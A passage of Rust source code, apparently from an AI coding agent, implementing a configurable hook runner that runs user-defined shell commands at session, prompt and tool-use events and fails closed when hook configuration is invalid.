//! Extensible full-lifecycle hook runner.
//!
//! Loads optional hook definitions from `hooks.toml` in Builder's user
//! configuration directory (`~/.config/buildog` by default) and, for
//! a trusted workspace only (see [`builder_config::trust`]), `<workspace>/.buildog/hooks.toml`.
//! Absent files are skipped so default execution is a zero-overhead no-op. A
//! configured file that cannot be read, parsed, or validated fails closed: every
//! blocking hook check refuses execution until it is fixed. A field no hook has
//! fails a hook that can block, since the guard may not do what was meant, and
//! only warns for one that cannot.
//!
//! Supported lifecycle events:
//! - `SessionStart` (`[[session_start]]`): runs when a session opens.
//! - `SessionEnd` (`[[session_end]]`): runs when a session closes.
//! - `UserPromptSubmit` (`[[user_prompt_submit]]`): runs before a user prompt is
//!   submitted; may block or inject `additionalContext`.
//! - `PreToolUse` (`[[pre_tool_use]]`): inspects tool name, target path, and
//!   arguments; may allow, block, rewrite tool arguments via `updatedInput`, or
//!   inject `additionalContext`.
//! - `PostToolUse` (`[[post_tool_use]]`): runs after tool execution and returns
//!   compact, secret-redacted feedback.
//! - `Stop` (`[[stop]]`): runs when the main agent finishes a turn.
//! - `SubagentStop` (`[[subagent_stop]]`): runs when a subagent finishes.
//! - `PreCompact` (`[[pre_compact]]`): runs before context compaction; may block
//!   or inject `additionalContext`.
//! - `Notification` (`[[notification]]`): runs on notable agent notifications.
//!
//! Every hook runs in a secret-scrubbed environment with a bounded timeout and
//! process-group cleanup on cancellation or expiry.
//!
//! Hooks are user-configured and trusted, so they receive the raw, complete
//! payload as JSON on stdin: `PreToolUse` sees the call's unredacted arguments
//! (a secret scanner must see a secret to block it) and `PostToolUse` sees the
//! output the tool returned. Nothing is truncated, so a guard always judges the
//! whole call, however long.
//! Hook output is untrusted text bound for the model, so it is redacted before
//! it leaves this module.

use crate::{process::ManagedChild, safe_io, security::env, security::redact};
use anyhow::{Context, Result, ensure};
use builder_config::{Gated, trust::HOOKS_FILE};
use builder_core::text::{ELLIPSIS, clip_marked};
use globset::{Glob, GlobSet, GlobSetBuilder};
use serde::{Deserialize, de::IgnoredAny};
use serde_json::{Value, json};
use std::{collections::BTreeMap, path::Path, process::Stdio, time::Duration};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

const DEFAULT_PRE_TIMEOUT_SECS: u64 = 10;
const MAX_PRE_TIMEOUT_SECS: u64 = 60;
const DEFAULT_POST_TIMEOUT_SECS: u64 = 15;
const MAX_POST_TIMEOUT_SECS: u64 = 120;
const MAX_HOOK_OUTPUT_BYTES: usize = 4 * 1024;
/// Maximum `hooks.toml` file size accepted when reading user-global hooks (1 MiB).
const MAX_HOOKS_CONFIG_BYTES: u64 = 1024 * 1024;

/// All supported hook lifecycle events.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum HookEvent {
    SessionStart,
    SessionEnd,
    UserPromptSubmit,
    PreToolUse,
    PostToolUse,
    Stop,
    SubagentStop,
    PreCompact,
    Notification,
}

impl HookEvent {
    /// Wire/environment name of this event (snake_case).
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::SessionStart => "session_start",
            Self::SessionEnd => "session_end",
            Self::UserPromptSubmit => "user_prompt_submit",
            Self::PreToolUse => "pre_tool_use",
            Self::PostToolUse => "post_tool_use",
            Self::Stop => "stop",
            Self::SubagentStop => "subagent_stop",
            Self::PreCompact => "pre_compact",
            Self::Notification => "notification",
        }
    }

    /// Human-readable PascalCase label used in trust review and diagnostics.
    pub const fn display_name(self) -> &'static str {
        match self {
            Self::SessionStart => "SessionStart",
            Self::SessionEnd => "SessionEnd",
            Self::UserPromptSubmit => "UserPromptSubmit",
            Self::PreToolUse => "PreToolUse",
            Self::PostToolUse => "PostToolUse",
            Self::Stop => "Stop",
            Self::SubagentStop => "SubagentStop",
            Self::PreCompact => "PreCompact",
            Self::Notification => "Notification",
        }
    }

    /// Whether a hook on this event may refuse/block the operation.
    pub const fn can_block(self) -> bool {
        matches!(
            self,
            Self::UserPromptSubmit | Self::PreToolUse | Self::PreCompact
        )
    }

    /// Non-tool lifecycle events in deterministic order.
    pub const LIFECYCLE_EVENTS: [Self; 7] = [
        Self::SessionStart,
        Self::SessionEnd,
        Self::UserPromptSubmit,
        Self::Stop,
        Self::SubagentStop,
        Self::PreCompact,
        Self::Notification,
    ];
}

/// Declarative TOML schema for `.buildog/hooks.toml` and `~/.config/buildog/hooks.toml`.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct HookConfig {
    pub session_start: Vec<LifecycleHook>,
    pub session_end: Vec<LifecycleHook>,
    pub user_prompt_submit: Vec<LifecycleHook>,
    pub pre_tool_use: Vec<PreToolHook>,
    pub post_tool_use: Vec<PostToolHook>,
    pub stop: Vec<LifecycleHook>,
    pub subagent_stop: Vec<LifecycleHook>,
    pub pre_compact: Vec<LifecycleHook>,
    pub notification: Vec<LifecycleHook>,
}

/// One lifecycle hook entry (`[[session_start]]`, `[[session_end]]`,
/// `[[user_prompt_submit]]`, `[[stop]]`, `[[subagent_stop]]`,
/// `[[pre_compact]]`, `[[notification]]`).
#[derive(Debug, Clone, Deserialize)]
pub struct LifecycleHook {
    pub name: String,
    /// Optional case-insensitive filter matched against event-specific subject
    /// (e.g. notification category or subagent description). Empty/`None`/`"*"`
    /// matches all occurrences.
    #[serde(default)]
    pub matcher: Option<String>,
    /// Shell command to execute.
    pub command: String,
    /// Execution deadline in seconds (default 10, max 60).
    #[serde(default)]
    pub timeout_secs: Option<u64>,
    /// If true, hook errors/timeouts allow the operation instead of blocking
    /// (applicable to blocking events such as `UserPromptSubmit` and `PreCompact`).
    #[serde(default)]
    pub fail_open: bool,
    /// Fields no hook has: an error for an event that can block, a warning for
    /// the others.
    #[serde(flatten)]
    unknown: UnknownFields,
}

/// The fields of a hook entry that are not a hook's, by name.
type UnknownFields = BTreeMap<String, IgnoredAny>;

/// One `[[pre_tool_use]]` hook entry.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PreToolHook {
    pub name: String,
    /// Tool names this hook applies to (e.g. `["shell", "write_file"]`).
    /// Empty means all tools.
    #[serde(default)]
    pub tools: Vec<String>,
    /// Optional workspace-relative path globs (e.g. `["**/*.rs"]`).
    /// When non-empty, only runs for tools targeting a matching path.
    #[serde(default)]
    pub path_globs: Vec<String>,
    /// Shell command to execute.
    pub command: String,
    /// Execution deadline in seconds (default 10, max 60).
    #[serde(default)]
    pub timeout_secs: Option<u64>,
    /// If true, hook errors/timeouts allow the tool call instead of blocking.
    #[serde(default)]
    pub fail_open: bool,
}

/// One `[[post_tool_use]]` hook entry.
#[derive(Debug, Clone, Deserialize)]
pub struct PostToolHook {
    pub name: String,
    /// Tool names this hook applies to (e.g. `["write_file", "edit_file", "multi_edit", "apply_patch"]`).
    /// Empty means all tools.
    #[serde(default)]
    pub tools: Vec<String>,
    /// Optional workspace-relative path globs (e.g. `["**/*.rs"]`).
    #[serde(default)]
    pub path_globs: Vec<String>,
    /// Shell command to execute.
    pub command: String,
    /// Execution deadline in seconds (default 15, max 120).
    #[serde(default)]
    pub timeout_secs: Option<u64>,
    /// Run even when the tool itself failed (default false: only on success).
    #[serde(default)]
    pub run_on_error: bool,
    /// Accepted so that both tool hooks take it. The tool has already run, so
    /// an error or timeout here never blocks, whatever this says.
    #[serde(default)]
    pub fail_open: bool,
    /// Fields no hook has, which only warn: this hook cannot block.
    #[serde(flatten)]
    unknown: UnknownFields,
}

/// Invocation metadata supplied to `PreToolUse` and `PostToolUse` hooks.
#[derive(Debug, Clone)]
pub struct HookContext {
    pub tool_name: String,
    /// The targeted file as a normalized workspace-relative path, the form
    /// `path_globs` match: `./x`, `a/../x`, absolute paths inside the
    /// workspace, and symlinked parents all arrive as the same path.
    pub path: Option<String>,
    pub arguments: Value,
}

/// Decision returned by [`HookRunner::run_pre_tool_use`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PreToolDecision {
    Allow,
    AllowWith {
        updated_input: Option<Value>,
        additional_context: Option<String>,
        /// A hook wants the user asked before the call runs, and why.
        ask: Option<String>,
    },
    Block {
        hook: String,
        reason: String,
    },
}

/// Compact feedback returned by a single `PostToolUse` hook.
#[derive(Debug, Clone)]
pub struct PostToolOutput {
    pub hook: String,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub output: String,
}

/// Output captured from a single lifecycle hook invocation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LifecycleHookOutput {
    pub hook: String,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub output: String,
}

/// Aggregated outcome of running all hooks registered for a lifecycle event.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct LifecycleOutcome {
    /// If set, `(hook_name, reason)` that blocked a blocking lifecycle event.
    pub blocked: Option<(String, String)>,
    /// Redacted `additionalContext` strings emitted by hooks for this event.
    pub additional_context: Vec<String>,
    /// Compact outputs collected from each executed hook.
    pub outputs: Vec<LifecycleHookOutput>,
}

impl LifecycleOutcome {
    /// Combined `additionalContext` block, if any hook supplied one.
    pub fn joined_context(&self) -> Option<String> {
        (!self.additional_context.is_empty()).then(|| self.additional_context.join("\n"))
    }
}

/// Configured hook runner. Cheap to clone; no-op when empty.
#[derive(Debug, Clone, Default)]
pub struct HookRunner {
    config: HookConfig,
    /// Precompiled `path_globs` matchers parallel to `config.pre_tool_use`.
    pre_matchers: Vec<Option<GlobSet>>,
    /// Precompiled `path_globs` matchers parallel to `config.post_tool_use`.
    post_matchers: Vec<Option<GlobSet>>,
    /// Why a configured hooks file could not be honored. While set, every
    /// `PreToolUse` check blocks: an unreadable guard must not mean no guard.
    load_error: Option<String>,
    /// What was ignored in hooks that are honored all the same.
    warnings: Vec<String>,
}

/// Hook name reported when a broken configuration blocks a call.
const INVALID_CONFIG_HOOK: &str = "hooks-config";

impl HookRunner {
    /// Create a no-op hook runner with no configured hooks.
    pub fn empty() -> Self {
        Self::default()
    }

    /// Parse hooks from TOML source text.
    pub fn from_toml(source: &str) -> Result<Self> {
        Self::from_config(parse_config(source)?)
    }

    /// Construct directly from a [`HookConfig`], validating entries and
    /// precompiling all `path_globs` matchers once.
    pub fn from_config(config: HookConfig) -> Result<Self> {
        let matchers = validate_and_compile(&config)?;
        Ok(Self {
            config,
            pre_matchers: matchers.pre,
            post_matchers: matchers.post,
            load_error: None,
            warnings: matchers.warnings,
        })
    }

    /// Load hooks from user-global (`hooks.toml` in `config_dir`, Builder's
    /// user configuration directory, unless `BUILDOG_DISABLE_USER_HOOKS=1`)
    /// and from the workspace's `.buildog/hooks.toml` as the trust gate read
    /// it: `workspace` is [`builder_config::Gate::honored`] for
    /// [`HOOKS_FILE`], which is nothing for an untrusted workspace. Missing
    /// files are ignored. A file that exists but is unreadable, unparsable,
    /// or invalid is not skipped: the runner blocks every call until it is
    /// fixed (see [`Self::load_error`]).
    pub fn load_for_workspace(workspace: &Gated, config_dir: &Path) -> Self {
        // The old name still counts: ignoring it would run hooks turned off.
        let user_path = if ["BUILDOG_DISABLE_USER_HOOKS", "BUILDER_DISABLE_USER_HOOKS"]
            .iter()
            .any(|name| std::env::var(name).as_deref() == Ok("1"))
        {
            None
        } else {
            Some(config_dir.join("hooks.toml"))
        };
        Self::load_from(user_path.as_deref(), workspace)
    }

    fn load_from(user_path: Option<&Path>, workspace: &Gated) -> Self {
        let mut combined = HookConfig::default();
        let mut pre_matchers = Vec::new();
        let mut post_matchers = Vec::new();
        let mut errors = Vec::new();
        let mut warnings = Vec::new();
        let mut absorb = |loaded: Result<Self>, path: &Path| match loaded {
            Ok(runner) => {
                combined.session_start.extend(runner.config.session_start);
                combined.session_end.extend(runner.config.session_end);
                combined
                    .user_prompt_submit
                    .extend(runner.config.user_prompt_submit);
                combined.pre_tool_use.extend(runner.config.pre_tool_use);
                combined.post_tool_use.extend(runner.config.post_tool_use);
                combined.stop.extend(runner.config.stop);
                combined.subagent_stop.extend(runner.config.subagent_stop);
                combined.pre_compact.extend(runner.config.pre_compact);
                combined.notification.extend(runner.config.notification);
                pre_matchers.extend(runner.pre_matchers);
                post_matchers.extend(runner.post_matchers);
                warnings.extend(
                    runner
                        .warnings
                        .iter()
                        .map(|warning| format!("{}: {warning}", path.display())),
                );
            }
            Err(error) => errors.push(format!("{}: {error:#}", path.display())),
        };

        if let Some(user_path) = user_path {
            match read_user_hooks_file(user_path) {
                Ok(Some(raw)) => absorb(Self::from_toml(&raw), user_path),
                Ok(None) => {}
                Err(error) => absorb(Err(error), user_path),
            }
        }
        let from_workspace = workspace
            .text("the file")
            .and_then(|text| text.map(Self::from_toml).transpose());
        match from_workspace {
            Ok(Some(runner)) => absorb(Ok(runner), Path::new(HOOKS_FILE)),
            Ok(None) => {}
            Err(error) => absorb(Err(error), Path::new(HOOKS_FILE)),
        }

        Self {
            config: combined,
            pre_matchers,
            post_matchers,
            load_error: (!errors.is_empty()).then(|| errors.join("; ")),
            warnings,
        }
    }

    /// What was ignored in hooks that are honored all the same, for the user.
    pub fn warnings(&self) -> &[String] {
        &self.warnings
    }

    /// Why the configured hooks could not be honored, if they could not.
    pub fn load_error(&self) -> Option<&str> {
        self.load_error.as_deref()
    }

    /// Returns true if no hooks are configured and none failed to load.
    pub fn is_empty(&self) -> bool {
        self.config.session_start.is_empty()
            && self.config.session_end.is_empty()
            && self.config.user_prompt_submit.is_empty()
            && self.config.pre_tool_use.is_empty()
            && self.config.post_tool_use.is_empty()
            && self.config.stop.is_empty()
            && self.config.subagent_stop.is_empty()
            && self.config.pre_compact.is_empty()
            && self.config.notification.is_empty()
            && self.load_error.is_none()
    }

    pub fn pre_hooks(&self) -> &[PreToolHook] {
        &self.config.pre_tool_use
    }

    pub fn post_hooks(&self) -> &[PostToolHook] {
        &self.config.post_tool_use
    }

    /// Return the configured lifecycle hooks for a non-tool [`HookEvent`].
    pub fn lifecycle_hooks(&self, event: HookEvent) -> &[LifecycleHook] {
        match event {
            HookEvent::SessionStart => &self.config.session_start,
            HookEvent::SessionEnd => &self.config.session_end,
            HookEvent::UserPromptSubmit => &self.config.user_prompt_submit,
            HookEvent::Stop => &self.config.stop,
            HookEvent::SubagentStop => &self.config.subagent_stop,
            HookEvent::PreCompact => &self.config.pre_compact,
            HookEvent::Notification => &self.config.notification,
            HookEvent::PreToolUse | HookEvent::PostToolUse => &[],
        }
    }

    /// Iterate all configured non-tool lifecycle hooks in deterministic event order.
    pub fn all_lifecycle_hooks(&self) -> Vec<(HookEvent, &LifecycleHook)> {
        let mut out = Vec::new();
        for event in HookEvent::LIFECYCLE_EVENTS {
            for hook in self.lifecycle_hooks(event) {
                out.push((event, hook));
            }
        }
        out
    }

    /// Run all matching `PreToolUse` hooks in order. Stops at the first block.
    /// Supports structured JSON `updatedInput` argument rewriting (chained across
    /// subsequent hooks) and `additionalContext` injection.
    pub async fn run_pre_tool_use(
        &self,
        workspace_root: &Path,
        ctx: &HookContext,
    ) -> PreToolDecision {
        self.run_pre_tool_use_rewriting(workspace_root, ctx, &|_| ctx.path.clone())
            .await
    }

    /// [`Self::run_pre_tool_use`], with `path_of` giving the [`HookContext::path`]
    /// of rewritten arguments, so the hooks that follow a rewrite are chosen by,
    /// and shown, the path the call will use.
    pub(crate) async fn run_pre_tool_use_rewriting(
        &self,
        workspace_root: &Path,
        ctx: &HookContext,
        path_of: &(dyn Fn(&Value) -> Option<String> + Sync),
    ) -> PreToolDecision {
        if let Some(error) = &self.load_error {
            return PreToolDecision::Block {
                hook: INVALID_CONFIG_HOOK.to_owned(),
                reason: format!(
                    "the hooks configuration is invalid, so tool calls are refused until it is fixed or removed: {error}"
                ),
            };
        }
        if self.config.pre_tool_use.is_empty() {
            return PreToolDecision::Allow;
        }

        let mut effective = ctx.clone();
        let mut updated_input: Option<Value> = None;
        let mut ask: Option<String> = None;
        let mut additional_contexts: Vec<String> = Vec::new();

        for (hook, matcher) in self.config.pre_tool_use.iter().zip(&self.pre_matchers) {
            if !matches_filter(&hook.tools, matcher.as_ref(), &effective) {
                continue;
            }
            let payload = build_payload("pre_tool_use", &effective, None, None);
            let timeout = hook
                .timeout_secs
                .unwrap_or(DEFAULT_PRE_TIMEOUT_SECS)
                .clamp(1, MAX_PRE_TIMEOUT_SECS);
            let run = run_hook_command(
                workspace_root,
                "pre_tool_use",
                &hook.command,
                Some(&effective),
                &payload,
                timeout,
            )
            .await;

            match run {
                Ok(outcome) => {
                    if outcome.timed_out {
                        if hook.fail_open {
                            continue;
                        }
                        return PreToolDecision::Block {
                            hook: hook.name.clone(),
                            reason: format!("hook timed out after {timeout}s"),
                        };
                    }
                    // Truncated stdout cannot be trusted to hold a complete JSON
                    // decision (e.g. a block payload cut at 4 KiB). Never fail open
                    // on a truncated JSON (or empty-prefix) payload unless the hook
                    // explicitly opted into `fail_open`, while allowing verbose
                    // plain-text hooks exiting 0 to pass through.
                    let trimmed_stdout = outcome.stdout.trim_start();
                    if outcome.stdout_truncated
                        && (trimmed_stdout.starts_with('{') || trimmed_stdout.is_empty())
                    {
                        if hook.fail_open {
                            continue;
                        }
                        return PreToolDecision::Block {
                            hook: hook.name.clone(),
                            reason: format!(
                                "hook stdout exceeded {MAX_HOOK_OUTPUT_BYTES} bytes and was truncated before a decision could be parsed"
                            ),
                        };
                    }
                    // Structured JSON decision on stdout overrides exit 0 if decision=="block".
                    // Unparseable JSON fails closed unless `fail_open` is set.
                    match parse_json_decision(&outcome.stdout) {
                        JsonHookOutcome::Block(block_reason) => {
                            return PreToolDecision::Block {
                                hook: hook.name.clone(),
                                reason: block_reason,
                            };
                        }
                        JsonHookOutcome::Malformed(parse_err) => {
                            if hook.fail_open {
                                continue;
                            }
                            return PreToolDecision::Block {
                                hook: hook.name.clone(),
                                reason: format!("hook emitted invalid JSON decision: {parse_err}"),
                            };
                        }
                        JsonHookOutcome::Allow {
                            updated_input: next_input,
                            additional_context,
                            ask: why,
                        } => {
                            if let Some(why) = why {
                                ask.get_or_insert(format!("hook '{}' asks: {why}", hook.name));
                            }
                            if let Some(next_input) = next_input {
                                // A later hook guards the path that will be used.
                                effective.path = path_of(&next_input);
                                effective.arguments = next_input.clone();
                                updated_input = Some(next_input);
                            }
                            if let Some(extra) = additional_context {
                                additional_contexts.push(extra);
                            }
                        }
                        JsonHookOutcome::NotJson => {}
                    }
                    if outcome.exit_code != Some(0) {
                        if hook.fail_open {
                            continue;
                        }
                        let reason = extract_reason(&outcome.stdout, &outcome.stderr)
                            .unwrap_or_else(|| {
                                format!(
                                    "hook exited with status {}",
                                    outcome
                                        .exit_code
                                        .map_or_else(|| "unknown".into(), |c| c.to_string())
                                )
                            });
                        return PreToolDecision::Block {
                            hook: hook.name.clone(),
                            reason,
                        };
                    }
                }
                Err(error) => {
                    if hook.fail_open {
                        continue;
                    }
                    return PreToolDecision::Block {
                        hook: hook.name.clone(),
                        reason: format!("hook failed to execute: {error:#}"),
                    };
                }
            }
        }

        if updated_input.is_none() && additional_contexts.is_empty() && ask.is_none() {
            PreToolDecision::Allow
        } else {
            PreToolDecision::AllowWith {
                ask,
                updated_input,
                additional_context: (!additional_contexts.is_empty())
                    .then(|| additional_contexts.join("\n")),
            }
        }
    }

    /// Run all configured hooks for a non-tool lifecycle event (`SessionStart`,
    /// `SessionEnd`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `PreCompact`,
    /// `Notification`).
    ///
    /// Blocking events (`UserPromptSubmit`, `PreCompact`) stop at the first
    /// blocking hook and fail closed on invalid hook configs or hook errors
    /// unless `fail_open = true`. Advisory events collect outputs and any
    /// `additionalContext` without aborting.
    pub async fn run_lifecycle(
        &self,
        workspace_root: &Path,
        event: HookEvent,
        matcher_target: Option<&str>,
        payload_fields: Value,
    ) -> LifecycleOutcome {
        let mut agg = LifecycleOutcome::default();
        if let Some(error) = &self.load_error {
            if event.can_block() {
                agg.blocked = Some((
                    INVALID_CONFIG_HOOK.to_owned(),
                    format!(
                        "the hooks configuration is invalid, so {} is refused until it is fixed or removed: {error}",
                        event.display_name()
                    ),
                ));
            }
            return agg;
        }
        let hooks = self.lifecycle_hooks(event);
        if hooks.is_empty() {
            return agg;
        }
        let stdin_payload = build_lifecycle_payload(event.as_str(), payload_fields);
        for hook in hooks {
            if !matches_lifecycle_matcher(hook.matcher.as_deref(), matcher_target) {
                continue;
            }
            let timeout = hook
                .timeout_secs
                .unwrap_or(DEFAULT_PRE_TIMEOUT_SECS)
                .clamp(1, MAX_PRE_TIMEOUT_SECS);
            let run = run_hook_command(
                workspace_root,
                event.as_str(),
                &hook.command,
                None,
                &stdin_payload,
                timeout,
            )
            .await;

            match run {
                Ok(outcome) => {
                    let combined = combine_outputs(&outcome.stdout, &outcome.stderr);
                    agg.outputs.push(LifecycleHookOutput {
                        hook: hook.name.clone(),
                        exit_code: outcome.exit_code,
                        timed_out: outcome.timed_out,
                        output: combined,
                    });
                    if outcome.timed_out {
                        if event.can_block() && !hook.fail_open {
                            agg.blocked = Some((
                                hook.name.clone(),
                                format!("hook timed out after {timeout}s"),
                            ));
                            return agg;
                        }
                        continue;
                    }
                    let trimmed_stdout = outcome.stdout.trim_start();
                    if outcome.stdout_truncated
                        && (trimmed_stdout.starts_with('{') || trimmed_stdout.is_empty())
                    {
                        if event.can_block() && !hook.fail_open {
                            agg.blocked = Some((
                                hook.name.clone(),
                                format!(
                                    "hook stdout exceeded {MAX_HOOK_OUTPUT_BYTES} bytes and was truncated before a decision could be parsed"
                                ),
                            ));
                            return agg;
                        }
                        continue;
                    }
                    match parse_json_decision(&outcome.stdout) {
                        JsonHookOutcome::Block(reason) => {
                            if event.can_block() {
                                agg.blocked = Some((hook.name.clone(), reason));
                                return agg;
                            }
                        }
                        JsonHookOutcome::Malformed(parse_err) => {
                            if event.can_block() && !hook.fail_open {
                                agg.blocked = Some((
                                    hook.name.clone(),
                                    format!("hook emitted invalid JSON decision: {parse_err}"),
                                ));
                                return agg;
                            }
                        }
                        JsonHookOutcome::Allow {
                            additional_context, ..
                        } => {
                            if let Some(extra) = additional_context {
                                agg.additional_context.push(extra);
                            }
                        }
                        JsonHookOutcome::NotJson => {}
                    }
                    if outcome.exit_code != Some(0) && event.can_block() && !hook.fail_open {
                        let reason = extract_reason(&outcome.stdout, &outcome.stderr)
                            .unwrap_or_else(|| {
                                format!(
                                    "hook exited with status {}",
                                    outcome
                                        .exit_code
                                        .map_or_else(|| "unknown".into(), |c| c.to_string())
                                )
                            });
                        agg.blocked = Some((hook.name.clone(), reason));
                        return agg;
                    }
                }
                Err(error) => {
                    agg.outputs.push(LifecycleHookOutput {
                        hook: hook.name.clone(),
                        exit_code: None,
                        timed_out: false,
                        output: format!("hook execution error: {error:#}"),
                    });
                    if event.can_block() && !hook.fail_open {
                        agg.blocked = Some((
                            hook.name.clone(),
                            format!("hook failed to execute: {error:#}"),
                        ));
                        return agg;
                    }
                }
            }
        }
        agg
    }

    /// Run all matching `PostToolUse` hooks and collect compact verification feedback.
    pub async fn run_post_tool_use(
        &self,
        workspace_root: &Path,
        ctx: &HookContext,
        succeeded: bool,
        tool_output: &str,
    ) -> Vec<PostToolOutput> {
        if self.config.post_tool_use.is_empty() {
            return Vec::new();
        }
        let payload = build_payload("post_tool_use", ctx, Some(succeeded), Some(tool_output));

        let mut results = Vec::new();
        for (hook, matcher) in self.config.post_tool_use.iter().zip(&self.post_matchers) {
            if !succeeded && !hook.run_on_error {
                continue;
            }
            if !matches_filter(&hook.tools, matcher.as_ref(), ctx) {
                continue;
            }
            let timeout = hook
                .timeout_secs
                .unwrap_or(DEFAULT_POST_TIMEOUT_SECS)
                .clamp(1, MAX_POST_TIMEOUT_SECS);
            match run_hook_command(
                workspace_root,
                "post_tool_use",
                &hook.command,
                Some(ctx),
                &payload,
                timeout,
            )
            .await
            {
                Ok(outcome) => {
                    let combined = combine_outputs(&outcome.stdout, &outcome.stderr);
                    results.push(PostToolOutput {
                        hook: hook.name.clone(),
                        exit_code: outcome.exit_code,
                        timed_out: outcome.timed_out,
                        output: combined,
                    });
                }
                Err(error) => {
                    results.push(PostToolOutput {
                        hook: hook.name.clone(),
                        exit_code: None,
                        timed_out: false,
                        output: format!("hook execution error: {error:#}"),
                    });
                }
            }
        }
        results
    }

    /// Format compact `PostToolUse` feedback block to append to a tool result.
    pub fn format_post_feedback(outputs: &[PostToolOutput]) -> Option<String> {
        if outputs.is_empty() {
            return None;
        }
        let mut sections = Vec::new();
        for item in outputs {
            let status = if item.timed_out {
                "timeout".to_owned()
            } else if item.exit_code == Some(0) {
                "ok".to_owned()
            } else {
                format!(
                    "exit={}",
                    item.exit_code
                        .map_or_else(|| "unknown".into(), |c| c.to_string())
                )
            };
            let trimmed = item.output.trim();
            if trimmed.is_empty() {
                sections.push(format!("[hook:{} {}]", item.hook, status));
            } else {
                sections.push(format!("[hook:{} {}]\n{}", item.hook, status, trimmed));
            }
        }
        Some(sections.join("\n"))
    }
}

fn read_user_hooks_file(path: &Path) -> Result<Option<String>> {
    let symlink_err = format!("Hooks config file cannot be a symlink: {}", path.display());
    let not_regular_err = format!(
        "Hooks config path is not a regular file: {}",
        path.display()
    );
    let changed_err = format!(
        "Hooks config changed after verification: {}",
        path.display()
    );
    let size_err = format!(
        "Hooks config exceeds {MAX_HOOKS_CONFIG_BYTES}-byte limit: {}",
        path.display()
    );
    safe_io::read_optional_regular_utf8(
        path,
        MAX_HOOKS_CONFIG_BYTES,
        &symlink_err,
        &not_regular_err,
        &changed_err,
        &size_err,
    )
}

fn parse_config(source: &str) -> Result<HookConfig> {
    // The parser's own rendering quotes source lines, which may hold secrets.
    toml::from_str(source)
        .map_err(|error| anyhow::anyhow!("Invalid hooks TOML: {}", error.message()))
}

fn compile_globs(hook_name: &str, patterns: &[String]) -> Result<Option<GlobSet>> {
    if patterns.is_empty() {
        return Ok(None);
    }
    let mut builder = GlobSetBuilder::new();
    for pattern in patterns {
        let glob = Glob::new(pattern)
            .with_context(|| format!("Invalid path_glob '{pattern}' in hook '{hook_name}'"))?;
        builder.add(glob);
    }
    Ok(Some(builder.build().with_context(|| {
        format!("Failed to compile path_globs in hook '{hook_name}'")
    })?))
}

struct CompiledMatchers {
    pre: Vec<Option<GlobSet>>,
    post: Vec<Option<GlobSet>>,
    warnings: Vec<String>,
}

fn validate_lifecycle_hooks(
    event: HookEvent,
    hooks: &[LifecycleHook],
    warnings: &mut Vec<String>,
) -> Result<()> {
    let label = event.display_name();
    for h in hooks {
        ensure!(
            !h.name.trim().is_empty(),
            "{label} hook name cannot be empty"
        );
        ensure!(
            !h.command.trim().is_empty(),
            "{label} hook '{}' command cannot be empty",
            h.name
        );
        check_unknown_fields(event, &h.name, &h.unknown, warnings)?;
    }
    Ok(())
}

fn validate_and_compile(config: &HookConfig) -> Result<CompiledMatchers> {
    let mut warnings = Vec::new();
    validate_lifecycle_hooks(
        HookEvent::SessionStart,
        &config.session_start,
        &mut warnings,
    )?;
    validate_lifecycle_hooks(HookEvent::SessionEnd, &config.session_end, &mut warnings)?;
    validate_lifecycle_hooks(
        HookEvent::UserPromptSubmit,
        &config.user_prompt_submit,
        &mut warnings,
    )?;
    validate_lifecycle_hooks(HookEvent::Stop, &config.stop, &mut warnings)?;
    validate_lifecycle_hooks(
        HookEvent::SubagentStop,
        &config.subagent_stop,
        &mut warnings,
    )?;
    validate_lifecycle_hooks(HookEvent::PreCompact, &config.pre_compact, &mut warnings)?;
    validate_lifecycle_hooks(HookEvent::Notification, &config.notification, &mut warnings)?;
    let mut pre = Vec::with_capacity(config.pre_tool_use.len());
    for h in &config.pre_tool_use {
        ensure!(
            !h.name.trim().is_empty(),
            "PreToolUse hook name cannot be empty"
        );
        ensure!(
            !h.command.trim().is_empty(),
            "PreToolUse hook '{}' command cannot be empty",
            h.name
        );
        check_tool_names(HookEvent::PreToolUse, &h.name, &h.tools, &mut warnings);
        pre.push(compile_globs(&h.name, &h.path_globs)?);
    }
    let mut post = Vec::with_capacity(config.post_tool_use.len());
    for h in &config.post_tool_use {
        ensure!(
            !h.name.trim().is_empty(),
            "PostToolUse hook name cannot be empty"
        );
        ensure!(
            !h.command.trim().is_empty(),
            "PostToolUse hook '{}' command cannot be empty",
            h.name
        );
        check_unknown_fields(HookEvent::PostToolUse, &h.name, &h.unknown, &mut warnings)?;
        check_tool_names(HookEvent::PostToolUse, &h.name, &h.tools, &mut warnings);
        post.push(compile_globs(&h.name, &h.path_globs)?);
    }
    Ok(CompiledMatchers {
        pre,
        post,
        warnings,
    })
}

/// Refuse the `unknown` fields of a hook that can block: a misspelled filter
/// would guard something else than was meant. In any other hook they are
/// ignored with a warning, since refusing the file refuses every tool call.
fn check_unknown_fields(
    event: HookEvent,
    name: &str,
    unknown: &UnknownFields,
    warnings: &mut Vec<String>,
) -> Result<()> {
    for field in unknown.keys() {
        let problem = format!(
            "unknown field `{field}` in {} hook '{name}'",
            event.display_name()
        );
        ensure!(!event.can_block(), "{problem}");
        warnings.push(format!("ignored {problem}"));
    }
    Ok(())
}

fn matches_lifecycle_matcher(matcher: Option<&str>, target: Option<&str>) -> bool {
    let Some(pattern) = matcher
        .map(str::trim)
        .filter(|m| !m.is_empty() && *m != "*")
    else {
        return true;
    };
    let Some(subject) = target else {
        return false;
    };
    subject
        .to_ascii_lowercase()
        .contains(&pattern.to_ascii_lowercase())
}

fn build_lifecycle_payload(event: &str, fields: Value) -> Vec<u8> {
    let mut obj = match fields {
        Value::Object(map) => Value::Object(map),
        other => json!({ "data": other }),
    };
    obj["event"] = Value::String(event.to_owned());
    obj.to_string().into_bytes()
}

/// Whether a hook's `tools` entry covers `tool`: its name, `*`, or the start
/// of a name before a final `*` (`mcp__github__*`). `shell` covers `shell_bg`,
/// which runs the same commands, as it does in `[permissions]`.
fn covers_tool(entry: &str, tool: &str) -> bool {
    entry == tool
